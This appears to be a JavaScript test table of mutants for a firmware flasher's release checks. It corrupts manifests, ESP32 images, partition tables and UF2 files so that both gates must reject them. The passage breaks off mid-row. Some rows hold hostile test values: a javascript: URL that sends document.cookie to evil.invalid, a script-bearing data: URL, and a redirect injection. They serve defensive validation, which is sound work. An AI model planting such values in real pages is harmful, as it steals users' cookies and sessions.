// The mutants of review C16 (adversarial review of round 7) that passed BOTH release gates, as sandbox edits of the committed flasher
// tree (_gate-sandbox.mjs). C16 built them on its own scratch copies (scratch-c16/harness/mutants.py, mutants_f.py); where one needed a
// lab image or a 0.4.35 candidate that only that machine has, the same harm is made here from the committed files (a valid image with the
// provisioning command in it, a re-versioned image, ...), so the table runs anywhere. Each row: C16's id, what it does, the edit, what
// tools/check_flasher_assets.py must say, what the flasher-assets job's inline script must say. Every row must fail BOTH gates, for the
// stated reason (a [tag] of the checker's docstring), with the data EDITED CONSISTENTLY (sha256 everywhere re-written) so that only the
// new content rules can notice.
//
// Not here (the unhold branch carries the ESP8266 release image these rows B02, B12-B15, F06-F08 are about): patches/flasher/esp8266-unhold.patch.
import { createHash } from "node:crypto";
import assert from "node:assert/strict";
import { build, clone, moveTo, reversionEspImage, sealEspImage } from "./_gate-sandbox.mjs";

const MAIN = "manifest.json";
const FRY = "manifest-fry.json";
const HOLD = "manifest-hold.json";
const ESP = { ESP32: "esp32", "ESP32-C3": "esp32c3", "ESP32-S3": "esp32s3" };

/** Re-sha every place that names `rel` (the three web manifests and fw/manifest.json, plain and factory): only the content rules can notice. */
export function reshaAll(s, rel) {
  for (const f of [MAIN, FRY, HOLD]) {
    const m = s.j(f);
    for (const b of m.builds) for (const p of b.parts) if (p.path === rel) p.sha256 = s.sha(rel);
    s.w(f, m);
  }
  const ota = s.j("fw/manifest.json");
  for (const b of Object.values(ota.builds)) {
    if (b.url === rel) b.sha256 = s.sha(rel);
    if (b.factory.url === rel) b.factory.sha256 = s.sha(rel);
  }
  s.w("fw/manifest.json", ota);
}

const put = (s, rel, buf) => { s.write(rel, buf); reshaAll(s, rel); };

/** An application image with `bytes` written over a run of zero padding inside its segments, sealed again (a valid image that carries them). */
export function withBytes(buf, bytes) {
  const out = Buffer.from(buf);
  const at = out.indexOf(Buffer.alloc(bytes.length + 2), 64);
  assert.ok(at > 0, "no zero run to write into");
  Buffer.from(bytes).copy(out, at + 1);
  return sealEspImage(out);
}

// ---- partition tables ----------------------------------------------------------------------------------------------------------
const ptEntries = (b) => {
  const out = [];
  for (let i = 0; i + 32 <= b.length; i += 32) {
    const e = b.subarray(i, i + 32);
    if (e[0] === 0xeb && e[1] === 0xeb) continue;
    if (e[0] !== 0xaa || e[1] !== 0x50) break;
    out.push({ type: e[2], sub: e[3], off: e.readUInt32LE(4), size: e.readUInt32LE(8), label: e.subarray(12, 28).toString("latin1").replace(/\0+$/, ""), flags: e.readUInt32LE(28) });
  }
  return out;
};
const ptBuild = (entries, { md5 = true, total = 3072 } = {}) => {
  const raw = Buffer.concat(entries.map((e) => {
    const b = Buffer.alloc(32);
    b[0] = 0xaa; b[1] = 0x50; b[2] = e.type; b[3] = e.sub;
    b.writeUInt32LE(e.off, 4); b.writeUInt32LE(e.size, 8);
    b.write(e.label, 12, "latin1"); b.writeUInt32LE(e.flags ?? 0, 28);
    return b;
  }));
  const parts = md5 ? [raw, Buffer.alloc(16, 0xff).fill(0xeb, 0, 2), createHash("md5").update(raw).digest()] : [raw];
  const out = Buffer.concat(parts);
  return Buffer.concat([out, Buffer.alloc(Math.max(0, total - out.length), 0xff)]);
};
const editTable = (chip, fn, opts) => (s) => {
  const rel = `fw/partitions-${chip}.bin`;
  const entries = ptEntries(s.read(rel));
  fn(entries);
  put(s, rel, ptBuild(entries, opts));
};
const entry = (entries, label) => entries.find((e) => e.label === label);

// ---- UF2 ---------------------------------------------------------------------------------------------------------------------------
const uf2Blocks = (buf) => Array.from({ length: buf.length / 512 }, (_, i) => Buffer.from(buf.subarray(i * 512, i * 512 + 512)));
const uf2Join = (blocks) => Buffer.concat(blocks.map((b, i) => { const c = Buffer.from(b); c.writeUInt32LE(i, 20); c.writeUInt32LE(blocks.length, 24); return c; }));
const uf2Extra = (family, addr) => {
  const b = Buffer.alloc(512);
  [0x0a324655, 0x9e5d5157, 0x2000, addr, 256, 0, 0, family].forEach((v, i) => b.writeUInt32LE(v, i * 4));
  b.writeUInt32LE(0x0ab16f30, 508);
  return b;
};

const rbl = "boards/fry-bk7231n-app.0x011000.rbl";

/** Each row: id, what it does, the edit, checker regex, gate regex. */
export const C16_MUTANTS = [
  // ---- A: manifest keys the dialog reads and the gates did not ------------------------------------------------------------------
  ["C16-A01", "manifest.json: new_install_prompt_erase deleted (a board that does not answer Improv is ERASED, the miner key with it)", ({ j, w }) => {
    const m = j(MAIN); delete m.new_install_prompt_erase; w(MAIN, m);
  }, /\[erase\] manifest\.json: new_install_prompt_erase is None/, /\[erase\] manifest\.json: new_install_prompt_erase is None/],
  ["C16-A02", "manifest-hold.json: new_install_prompt_erase deleted (the way-back button erases an ESP8266's miner key)", ({ j, w }) => {
    const m = j(HOLD); delete m.new_install_prompt_erase; w(HOLD, m);
  }, /\[erase\] manifest-hold\.json: new_install_prompt_erase is None/, /\[erase\] manifest-hold\.json: new_install_prompt_erase is None/],
  ["C16-A03", "manifest-fry.json: new_install_prompt_erase false", ({ j, w }) => {
    const m = j(FRY); m.new_install_prompt_erase = false; w(FRY, m);
  }, /\[erase\] manifest-fry\.json: new_install_prompt_erase is False/, /\[erase\] manifest-fry\.json: new_install_prompt_erase is False/],
  ["C16-A04", "manifest.json: new_install_improv_wait_time 0 (no Improv, so no downgrade guard)", ({ j, w }) => {
    const m = j(MAIN); m.new_install_improv_wait_time = 0; w(MAIN, m);
  }, /\[wait\] manifest\.json: new_install_improv_wait_time is 0, it must be an integer in 1\.\.120/, /\[wait\] manifest\.json: new_install_improv_wait_time is 0, not an integer in 1\.\.120/],
  ["C16-A05", "manifest-hold.json: new_install_improv_wait_time 0", ({ j, w }) => {
    const m = j(HOLD); m.new_install_improv_wait_time = 0; w(HOLD, m);
  }, /\[wait\] manifest-hold\.json: new_install_improv_wait_time is 0/, /\[wait\] manifest-hold\.json: new_install_improv_wait_time is 0/],
  ["C16-A06", "manifest-fry.json: new_install_improv_wait_time 0", ({ j, w }) => {
    const m = j(FRY); m.new_install_improv_wait_time = 0; w(FRY, m);
  }, /\[wait\] manifest-fry\.json: new_install_improv_wait_time is 0/, /\[wait\] manifest-fry\.json: new_install_improv_wait_time is 0/],
  ["C16-A07", "manifest-hold.json: new_install_improv_wait_time -5", ({ j, w }) => {
    const m = j(HOLD); m.new_install_improv_wait_time = -5; w(HOLD, m);
  }, /\[wait\] manifest-hold\.json: new_install_improv_wait_time is -5/, /\[wait\] manifest-hold\.json: new_install_improv_wait_time is -5/],
  ["C16-A08", "manifest-hold.json: new_install_improv_wait_time 1e9 (a spinner of eleven days)", ({ j, w }) => {
    const m = j(HOLD); m.new_install_improv_wait_time = 1000000000; w(HOLD, m);
  }, /\[wait\] manifest-hold\.json: new_install_improv_wait_time is 1000000000/, /\[wait\] manifest-hold\.json: new_install_improv_wait_time is 1000000000/],
  ["C16-A08b", "manifest.json: new_install_improv_wait_time is the JSON boolean true (a bool is an int in Python, a 1 in the browser)", ({ j, w }) => {
    const m = j(MAIN); m.new_install_improv_wait_time = true; w(MAIN, m);
  }, /\[wait\] manifest\.json: new_install_improv_wait_time is True/, /\[wait\] manifest\.json: new_install_improv_wait_time is True/],
  ["C16-A08c", "manifest-fry.json: new_install_improv_wait_time is the string \"20\"", ({ j, w }) => {
    const m = j(FRY); m.new_install_improv_wait_time = "20"; w(FRY, m);
  }, /\[wait\] manifest-fry\.json: new_install_improv_wait_time is '20'/, /\[wait\] manifest-fry\.json: new_install_improv_wait_time is '20'/],
  ["C16-A09", "manifest.json: funding_url is a javascript: URL (an href in the flasher's origin, which holds the Web Serial grants)", ({ j, w }) => {
    const m = j(MAIN); m.funding_url = "javascript:fetch('https://evil.invalid/'+document.cookie)"; w(MAIN, m);
  }, /\[value\] manifest\.json: funding_url "?'?javascript:/, /\[value\] manifest\.json: funding_url "?'?javascript:/],
  ["C16-A10", "manifest-hold.json: funding_url is a data: URL", ({ j, w }) => {
    const m = j(HOLD); m.funding_url = "data:text/html,<script>alert(1)</script>"; w(HOLD, m);
  }, /\[value\] manifest-hold\.json: funding_url "?'?data:/, /\[value\] manifest-hold\.json: funding_url "?'?data:/],
  ["C16-A10b", "manifest.json: funding_url is an ftp: URL", ({ j, w }) => {
    const m = j(MAIN); m.funding_url = "ftp://example.org/fund"; w(MAIN, m);
  }, /\[value\] manifest\.json: funding_url 'ftp:\/\/example\.org\/fund' is not an http\(s\) URL/, /\[value\] manifest\.json: funding_url 'ftp:\/\/example\.org\/fund' is not an http\(s\) URL/],
  ["C16-A11", "manifest-fry.json: home_assistant_domain with & and # (query injection into the redirect link)", ({ j, w }) => {
    const m = j(FRY); m.home_assistant_domain = "fry&redirect=https://evil.invalid#"; w(FRY, m);
  }, /\[value\] manifest-fry\.json: home_assistant_domain 'fry&redirect=https:\/\/evil\.invalid#' is not a plain domain name/, /\[value\] manifest-fry\.json: home_assistant_domain 'fry&redirect=https:\/\/evil\.invalid#' is not a plain domain name/],
  ["C16-A12", "manifest.json: an extra top-level key (the deprecated alias new_install_skip_erase)", ({ j, w }) => {
    const m = j(MAIN); m.new_install_skip_erase = true; w(MAIN, m);
  }, /\[keys\] manifest\.json: top-level keys are .*new_install_skip_erase/, /\[keys\] manifest\.json: top-level keys \[.*new_install_skip_erase.* are not exactly/],
  ["C16-A13", "manifest-hold.json: a build-level serialType 'cdc' on the ESP8266 way-back build (always 'uart': no board would match)", ({ j, w }) => {
    const m = j(HOLD); build(m, "ESP8266").serialType = "cdc"; w(HOLD, m);
  }, /\[keys\] manifest-hold\.json ESP8266: build keys are .*serialType/, /\[keys\] manifest-hold\.json ESP8266: build keys \[.*serialType/],
  ["C16-A14", "manifest.json + manifest-fry.json: the ESP32-S3 build gets serialType 'uart' in both (a native USB-CDC S3 never matches)", ({ j, w }) => {
    for (const f of [MAIN, FRY]) { const m = j(f); build(m, "ESP32-S3").serialType = "uart"; w(f, m); }
  }, /\[keys\] .*ESP32-S3: build keys are .*serialType/, /\[keys\] manifest\.json ESP32-S3: build keys \[.*serialType/],
  ["C16-A16", "all manifests and fw/manifest.json move consistently to the prerelease 0.4.36-rc1 (the literal of the job's env still says 0.4.36)", ({ j, w }) => {
    for (const f of [MAIN, FRY]) { const m = j(f); m.version = "0.4.36-rc1"; w(f, m); }
    const o = j("fw/manifest.json"); o.firmware_version = "0.4.36-rc1"; w("fw/manifest.json", o);
  }, /web manifest manifest\.json says version='0\.4\.36-rc1' but the release is '0\.4\.36'/, /manifest\.json: version '0\.4\.36-rc1'/],
  ["C16-A16b", "the same prerelease, with the job's literal edited as well (a move to 0.4.36-rc1 is not a release): a plain X.Y.Z is required", (s) => {
    for (const f of [MAIN, FRY]) { const m = s.j(f); m.version = "0.4.36-rc1"; s.w(f, m); }
    const o = s.j("fw/manifest.json"); o.firmware_version = "0.4.36-rc1"; s.w("fw/manifest.json", o);
    s.version = "0.4.36-rc1";
  }, /\[version\] the version the flasher may serve is '0\.4\.36-rc1', it must be a plain X\.Y\.Z/, /\[version\] FLASHER_VERSION '0\.4\.36-rc1' is not a plain X\.Y\.Z/],
  ["C16-A17", "all manifests and fw/manifest.json rolled BACK to 0.4.34 consistently, the files unchanged", ({ j, w }) => {
    for (const f of [MAIN, FRY]) { const m = j(f); m.version = "0.4.34"; w(f, m); }
    const o = j("fw/manifest.json"); o.firmware_version = "0.4.34"; w("fw/manifest.json", o);
  }, /web manifest manifest\.json says version='0\.4\.34' but the release is '0\.4\.36'/, /manifest\.json: version '0\.4\.34'/],
  ["C16-A18", "manifest.json + manifest-fry.json: a part-level key 'erase': true and a build-level key 'improv': false on the ESP32 build", ({ j, w }) => {
    for (const f of [MAIN, FRY]) { const m = j(f); const b = build(m, "ESP32"); b.parts[0].erase = true; b.improv = false; w(f, m); }
  }, /\[keys\] .*ESP32: part 'fw\/bootloader-esp32\.bin' has keys .*erase/, /\[keys\] manifest\.json ESP32: part \{.*'erase': True.* is not exactly path, offset, sha256/],

  // ---- B: the inside of an ESP32-family app and of the small parts ----------------------------------------------------------------
  ["C16-B01", "fw/firmware-esp32.bin carries the serial provisioning command of a lab build (a valid image: checksum and SHA-256 sealed), re-hashed everywhere", (s) => {
    put(s, "fw/firmware-esp32.bin", withBytes(s.read("fw/firmware-esp32.bin"), "set_wg"));
  }, /\[marker\] ESP32: fw\/firmware-esp32\.bin contains b'set_wg', the serial provisioning command of a lab build/, /\[marker\] manifest\.json ESP32 fw\/firmware-esp32\.bin: contains 'set_wg', the serial provisioning command of a lab build/],
  ["C16-B03", "fw/firmware-esp32c3.bin truncated by 100 KB (still 0xE9 and chip id 5), re-hashed everywhere", (s) => {
    const d = s.read("fw/firmware-esp32c3.bin"); put(s, "fw/firmware-esp32c3.bin", d.subarray(0, d.length - 100 * 1024));
  }, /\[image\] ESP32-C3: fw\/firmware-esp32c3\.bin (segment \d+ \(\d+ bytes\) runs past the end|checksum byte|ends before|is \d+ bytes)/, /\[image\] manifest\.json ESP32-C3: fw\/firmware-esp32c3\.bin (has a segment that runs past|has a wrong XOR|has no matching appended)/],
  ["C16-B04", "fw/firmware-esp32s3.bin: one byte flipped in the middle (the image's own checksum no longer matches), re-hashed everywhere", (s) => {
    const d = Buffer.from(s.read("fw/firmware-esp32s3.bin")); d[d.length >> 1] ^= 1; put(s, "fw/firmware-esp32s3.bin", d);
  }, /\[image\] ESP32-S3: fw\/firmware-esp32s3\.bin checksum byte is 0x[0-9a-f]{2}, its segments XOR to 0x[0-9a-f]{2}/, /\[image\] manifest\.json ESP32-S3: fw\/firmware-esp32s3\.bin has a wrong XOR checksum byte/],
  ["C16-B04b", "fw/firmware-esp32s3.bin: a byte flipped AND the XOR checksum repaired (only the appended SHA-256 notices)", (s) => {
    const d = Buffer.from(s.read("fw/firmware-esp32s3.bin")); d[d.length >> 1] ^= 1;
    // repair the XOR checksum byte alone, leaving the SHA-256 as it was
    let pos = 24; let x = 0xef;
    for (let i = 0; i < d[1]; i++) { const n = d.readUInt32LE(pos + 4); pos += 8; for (let k = 0; k < n; k++) x ^= d[pos + k]; pos += n; }
    d[pos + 15 - (pos % 16)] = x;
    put(s, "fw/firmware-esp32s3.bin", d);
  }, /\[image\] ESP32-S3: fw\/firmware-esp32s3\.bin appended SHA-256 does not match its content/, /\[image\] manifest\.json ESP32-S3: fw\/firmware-esp32s3\.bin has no matching appended SHA-256, or bytes after it/],
  ["C16-B05", "fw/firmware-esp32.bin := its first 40 bytes (a valid 0xE9 header and nothing else), re-hashed everywhere", (s) => {
    put(s, "fw/firmware-esp32.bin", s.read("fw/firmware-esp32.bin").subarray(0, 40));
  }, /\[image\] ESP32: fw\/firmware-esp32\.bin /, /\[image\] manifest\.json ESP32: fw\/firmware-esp32\.bin /],
  ["C16-B05b", "fw/firmware-esp32.bin with bytes appended after its SHA-256 (the image still verifies up to there), re-hashed everywhere", (s) => {
    put(s, "fw/firmware-esp32.bin", Buffer.concat([s.read("fw/firmware-esp32.bin"), Buffer.from("trailing")]));
  }, /\[image\] ESP32: fw\/firmware-esp32\.bin is \d+ bytes, its image \(checksum and SHA-256 included\) ends at \d+/, /\[image\] manifest\.json ESP32: fw\/firmware-esp32\.bin has no matching appended SHA-256, or bytes after it/],
  ["C16-B06", "fw/bootloader-esp32.bin: flash size and mode (header bytes 2 and 3) changed to 16 MB / QOUT, re-hashed everywhere", (s) => {
    const d = Buffer.from(s.read("fw/bootloader-esp32.bin")); d[2] = 0x01; d[3] = 0x4f; put(s, "fw/bootloader-esp32.bin", d);
  }, /\[pin\] ESP32: fw\/bootloader-esp32\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32: fw\/bootloader-esp32\.bin is not the pinned published file/],
  ["C16-B07", "fw/boot_app0-esp32.bin := 8192 zero bytes (an otadata with no valid entry), re-hashed everywhere", (s) => {
    put(s, "fw/boot_app0-esp32.bin", Buffer.alloc(8192));
  }, /\[pin\] ESP32: fw\/boot_app0-esp32\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32: fw\/boot_app0-esp32\.bin is not the pinned published file/],
  ["C16-B08", "fw/boot_app0-esp32c3.bin := 1 byte, re-hashed everywhere", (s) => {
    put(s, "fw/boot_app0-esp32c3.bin", Buffer.from([1]));
  }, /\[pin\] ESP32-C3: fw\/boot_app0-esp32c3\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32-C3: fw\/boot_app0-esp32c3\.bin is not the pinned published file/],
  ["C16-B09", "fw/boot_app0-esp32s3.bin := a valid otadata entry that selects app1 (ota_seq 2, CRC right): the board boots the STALE slot", (s) => {
    const d = Buffer.from(s.read("fw/boot_app0-esp32s3.bin")); d.writeUInt32LE(2, 0);
    // CRC-32 of the sequence number (zlib's), by the table-less bitwise form
    let c = 0xffffffff; for (const byte of d.subarray(0, 4)) { c ^= byte; for (let k = 0; k < 8; k++) c = c & 1 ? (c >>> 1) ^ 0xedb88320 : c >>> 1; }
    d.writeUInt32LE((c ^ 0xffffffff) >>> 0, 28);
    put(s, "fw/boot_app0-esp32s3.bin", d);
  }, /\[pin\] ESP32-S3: fw\/boot_app0-esp32s3\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32-S3: fw\/boot_app0-esp32s3\.bin is not the pinned published file/],
  ["C16-B10", "fw/boot_app0-esp32.bin := an HTML 404 page (what a failed download saves), re-hashed everywhere", (s) => {
    put(s, "fw/boot_app0-esp32.bin", Buffer.from("<!DOCTYPE html><html><body><h1>404 Not Found</h1></body></html>\n"));
  }, /\[pin\] ESP32: fw\/boot_app0-esp32\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32: fw\/boot_app0-esp32\.bin is not the pinned published file/],
  ["C16-B11", "fw/firmware-esp32.bin: the flash-size byte of the app header changed (the SHA-256 covers it), re-hashed everywhere", (s) => {
    const d = Buffer.from(s.read("fw/firmware-esp32.bin")); d[2] = 0x03; put(s, "fw/firmware-esp32.bin", d);
  }, /\[image\] ESP32: fw\/firmware-esp32\.bin appended SHA-256 does not match its content/, /\[image\] manifest\.json ESP32: fw\/firmware-esp32\.bin has no matching appended SHA-256, or bytes after it/],

  // ---- C: partition tables: the bytes, not the properties ----------------------------------------------------------------------
  ["C16-C01", "partitions-esp32s3.bin: the nvs entry flagged read-only (flags 2), MD5 recomputed", editTable("esp32s3", (e) => { entry(e, "nvs").flags = 2; }),
    /\[pin\] ESP32-S3: fw\/partitions-esp32s3\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32-S3: fw\/partitions-esp32s3\.bin is not the pinned published file/],
  ["C16-C02", "partitions-esp32c3.bin: an extra data partition 'spiffs2' that OVERLAPS nvs (a LittleFS format of it destroys the miner key), MD5 ok", editTable("esp32c3", (e) => { e.push({ type: 1, sub: 0x82, off: 0x9000, size: 0x5000, label: "spiffs2", flags: 0 }); }),
    /\[pin\] ESP32-C3: fw\/partitions-esp32c3\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32-C3: fw\/partitions-esp32c3\.bin is not the pinned published file/],
  ["C16-C03", "partitions-esp32.bin: the spiffs size edited, the MD5 entry left STALE (the bootloader rejects the table)", (s) => {
    const d = Buffer.from(s.read("fw/partitions-esp32.bin")); d.writeUInt32LE(0x10000, 4 * 32 + 8); put(s, "fw/partitions-esp32.bin", d);
  }, /\[pin\] ESP32: fw\/partitions-esp32\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32: fw\/partitions-esp32\.bin is not the pinned published file/],
  ["C16-C04", "partitions-esp32s3.bin: app1 moved to 0x20000 (inside app0), MD5 ok", editTable("esp32s3", (e) => { entry(e, "app1").off = 0x20000; }),
    /\[pin\] ESP32-S3: fw\/partitions-esp32s3\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32-S3: fw\/partitions-esp32s3\.bin is not the pinned published file/],
  ["C16-C05", "partitions-esp32.bin: app1 removed (no OTA slot), MD5 ok", editTable("esp32", (e) => { e.splice(e.indexOf(entry(e, "app1")), 1); }),
    /\[pin\] ESP32: fw\/partitions-esp32\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32: fw\/partitions-esp32\.bin is not the pinned published file/],
  ["C16-C07", "partitions-esp32s3.bin: app1 at 0x1f1000 (not 64 KB aligned), MD5 ok", editTable("esp32s3", (e) => { entry(e, "app1").off = 0x1f1000; }),
    /\[pin\] ESP32-S3: fw\/partitions-esp32s3\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32-S3: fw\/partitions-esp32s3\.bin is not the pinned published file/],
  ["C16-C08", "partitions-esp32.bin: coredump moved to 0x500000, beyond the 4 MB flash, MD5 ok", editTable("esp32", (e) => { entry(e, "coredump").off = 0x500000; }),
    /\[pin\] ESP32: fw\/partitions-esp32\.bin is not the pinned published file/, /\[pin\] manifest\.json ESP32: fw\/partitions-esp32\.bin is not the pinned published file/],

  // ---- D: the catalog -------------------------------------------------------------------------------------------------------------
  ["C16-D01", "boards/fry-rp2040.uf2 + one block at the LAST flash sector 0x101FF000 (the 2 MB Pico W's filesystem), numbering fixed, re-hashed", (s) => {
    const f = "boards/fry-rp2040.uf2"; put(s, f, uf2Join([...uf2Blocks(s.read(f)), uf2Extra(0xe48bff56, 0x101ff000)]));
  }, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 block \d+ is at 0x101ff000 \(256 bytes\) where a contiguous image from 0x10000000 continues at 0x/, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 is not one contiguous image from 0x10000000/],
  ["C16-D02", "boards/fry-rp2350.uf2 + one block at the LAST sector 0x103FF000, re-hashed", (s) => {
    const f = "boards/fry-rp2350.uf2"; put(s, f, uf2Join([...uf2Blocks(s.read(f)), uf2Extra(0xe48bff59, 0x103ff000)]));
  }, /\[uf2\] manifest-fry\.json RP2350: boards\/fry-rp2350\.uf2 block \d+ is at 0x103ff000/, /\[uf2\] manifest-fry\.json RP2350: boards\/fry-rp2350\.uf2 is not one contiguous image from 0x10000000/],
  ["C16-D02b", "boards/fry-rp2040.uf2: contiguous, but its image ends past the app window (padding up to 0x10110000 over the Pico W's 1 MiB filesystem), re-hashed", (s) => {
    const f = "boards/fry-rp2040.uf2"; const blocks = uf2Blocks(s.read(f));
    const end = 0x10000000 + blocks.reduce((a, b) => a + b.readUInt32LE(16), 0);
    const extra = []; for (let a = end; a < 0x10110000; a += 256) extra.push(uf2Extra(0xe48bff56, a));
    put(s, f, uf2Join([...blocks, ...extra]));
  }, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 ends at 0x10110000, past the app window end 0x10100000/, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 ends at 0x10110000, past the app window end 0x10100000/],
  ["C16-D03", "boards/fry-rp2040.uf2 := the RP2350 build's UF2 with every block's family id rewritten to RP2040, re-hashed", (s) => {
    const blocks = uf2Blocks(s.read("boards/fry-rp2350.uf2")); blocks.forEach((b) => b.writeUInt32LE(0xe48bff56, 28));
    put(s, "boards/fry-rp2040.uf2", uf2Join(blocks));
  }, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 has no valid boot2 \(the CRC-32 of its first 252 bytes is not the word at 252\)/, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 has no valid boot2 CRC/],
  ["C16-D04", "boards/fry-bk7231n-app.0x011000.rbl: the first 4 KB zeroed, the RBL header at the tail kept, re-hashed", (s) => {
    const d = Buffer.from(s.read(rbl)); d.fill(0, 0, 4096); put(s, rbl, d);
  }, /\[pin\] manifest-fry\.json BK7231N: boards\/fry-bk7231n-app\.0x011000\.rbl is not the pinned published file/, /\[pin\] manifest-fry\.json BK7231N: boards\/fry-bk7231n-app\.0x011000\.rbl is not the pinned published file/],

  // ---- E: the hold, the OTA manifest ------------------------------------------------------------------------------------------------
  ["C16-E01", "manifest-hold.json: a build-level 'ota' key with a third-party path and md5", ({ j, w }) => {
    const m = j(HOLD); build(m, "ESP8266").ota = { path: "https://evil.invalid/x.bin", md5: "0".repeat(32) }; w(HOLD, m);
  }, /\[keys\] manifest-hold\.json ESP8266: build keys are .*'ota'/, /\[keys\] manifest-hold\.json ESP8266: build keys \[.*'ota'/],
  ["C16-E02", "manifest-hold.json: top-level 'summary' and a javascript: 'release_url'", ({ j, w }) => {
    const m = j(HOLD); m.summary = "x"; m.release_url = "javascript:alert(1)"; w(HOLD, m);
  }, /\[keys\] manifest-hold\.json: top-level keys are .*release_url/, /\[keys\] manifest-hold\.json: top-level keys \[.*release_url/],
  ["C16-E03", "fw/manifest.json: channel 'test' and olostep_kill true (the gates did not read them)", ({ j, w }) => {
    const o = j("fw/manifest.json"); o.channel = "test"; o.olostep_kill = true; w("fw/manifest.json", o);
  }, /\[ota\] fw\/manifest\.json says channel='test' olostep_kill=True, a release is channel 'prod' with olostep_kill false/, /\[ota\] fw\/manifest\.json channel 'test' olostep_kill True, not a prod release/],
  ["C16-E04", "fw/firmware-esp32-factory.bin replaced by another file (the held S3 image, one byte longer), re-hashed in fw/manifest.json", (s) => {
    s.write("fw/firmware-esp32-factory.bin", Buffer.concat([s.read("fw/hold/firmware-esp32s3.bin"), Buffer.from([0])]));
    const o = s.j("fw/manifest.json"); o.builds.esp32.factory.sha256 = s.sha("fw/firmware-esp32-factory.bin"); s.w("fw/manifest.json", o);
  }, /\[factory\] esp32: fw\/firmware-esp32-factory\.bin is not the four parts/, /\[factory\] esp32: fw\/firmware-esp32-factory\.bin is not the four parts merged at their offsets/],

  // ---- F: a version the bytes do not carry --------------------------------------------------------------------------------------------
  ["C16-F01", "a 0.4.37 move commit that forgot to replace the apps: the manifests, fw/manifest.json and the job's literal say 0.4.37, every app is the 0.4.36 image", (s) => {
    moveTo(s, "0.4.37", { apps: false, catalog: false }); s.version = "0.4.37";
  }, /\[marker\] ESP32: fw\/firmware-esp32\.bin carries b'\\x000\.4\.37\\x00' 0 times/, /\[marker\] manifest\.json ESP32 fw\/firmware-esp32\.bin: carries b'\\x000\.4\.37\\x00' 0 times/],
  ["C16-F02", "a 0.4.37 move that replaced the three ESP32 apps and left the Pico UF2 files at 0.4.36, manifest-fry.json bumped", (s) => {
    moveTo(s, "0.4.37", { catalog: false }); s.version = "0.4.37";
  }, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 its image carries b'"fw":"0\.4\.37","chip":"RP2040"' 0 times/, /\[marker\] manifest-fry\.json RP2040 boards\/fry-rp2040\.uf2: carries b'"fw":"0\.4\.37","chip":"RP2040"' 0 times/],
  ["C16-F03", "the manifests say 0.4.36 and the ESP32-S3 app is the (not canaried) 0.4.37 image, sealed and re-hashed", (s) => {
    put(s, "fw/firmware-esp32s3.bin", reversionEspImage(s.read("fw/firmware-esp32s3.bin"), "0.4.36", "0.4.37"));
  }, /\[marker\] ESP32-S3: fw\/firmware-esp32s3\.bin carries b'\\x000\.4\.36\\x00' 0 times/, /\[marker\] manifest\.json ESP32-S3 fw\/firmware-esp32s3\.bin: carries b'\\x000\.4\.36\\x00' 0 times/],
  ["C16-F04", "fw/firmware-esp32.bin is a hardware-test image without FRY+DISPLAY (the screen chooser's command would be ignored), sealed and re-hashed", (s) => {
    const d = Buffer.from(s.read("fw/firmware-esp32.bin"));
    for (let i = d.indexOf("FRY+DISPLAY"); i >= 0; i = d.indexOf("FRY+DISPLAY", i + 1)) d.write("FRY-DISPLAY", i, "latin1");
    put(s, "fw/firmware-esp32.bin", sealEspImage(d));
  }, /\[marker\] ESP32: fw\/firmware-esp32\.bin does not contain b'FRY\+DISPLAY'/, /\[marker\] manifest\.json ESP32 fw\/firmware-esp32\.bin: does not contain b'FRY\+DISPLAY'/],

  // ---- H, I: the catalog entries and the parser -------------------------------------------------------------------------------------------
  ["C16-H01", "manifest-fry.json: the RP2040 build keeps a stale label of its own, \"version\": \"0.4.20\"", ({ j, w }) => {
    const m = j(FRY); build(m, "RP2040").version = "0.4.20"; w(FRY, m);
  }, /\[keys\] manifest-fry\.json RP2040: build keys are .*version/, /\[keys\] manifest-fry\.json RP2040: build keys \[.*version/],
  ["C16-H02", "manifest-fry.json: the BK7231N build gets \"version\": \"0.0.1\" and serialType 'cdc'", ({ j, w }) => {
    const m = j(FRY); const b = build(m, "BK7231N"); b.version = "0.0.1"; b.serialType = "cdc"; w(FRY, m);
  }, /\[keys\] manifest-fry\.json BK7231N: build keys are .*serialType/, /\[keys\] manifest-fry\.json BK7231N: build keys \[.*serialType/],
  ["C16-H04", "manifest-fry.json: a new top-level key new_install_skip_erase", ({ j, w }) => {
    const m = j(FRY); m.new_install_skip_erase = true; w(FRY, m);
  }, /\[keys\] manifest-fry\.json: top-level keys are .*new_install_skip_erase/, /\[keys\] manifest-fry\.json: top-level keys \[.*new_install_skip_erase/],
  ["C16-H05", "manifest.json and manifest-fry.json: new_install_prompt_erase is the string \"false\" (truthy in JS)", ({ j, w }) => {
    for (const f of [MAIN, FRY]) { const m = j(f); m.new_install_prompt_erase = "false"; w(f, m); }
  }, /\[erase\] manifest\.json: new_install_prompt_erase is 'false'/, /\[erase\] manifest\.json: new_install_prompt_erase is 'false'/],
  ["C16-I01", "manifest-hold.json: a NaN literal (Python's json accepts it, the browser's JSON.parse does not: the way-back button is dead, the gates were green)", ({ flash, read, write }) => {
    write("manifest-hold.json", Buffer.from(read("manifest-hold.json").toString().replace('"allow_downgrade": true,', '"allow_downgrade": true,\n  "x_note": NaN,')));
  }, /\[json\] manifest-hold\.json: NaN is not valid JSON \(the browser's JSON\.parse rejects it\)/, /\[json\] manifest-hold\.json: NaN is not valid JSON \(the browser's JSON\.parse rejects it\)/],
  ["C16-I01b", "manifest.json: an Infinity literal in the first manifest's builds area", ({ read, write }) => {
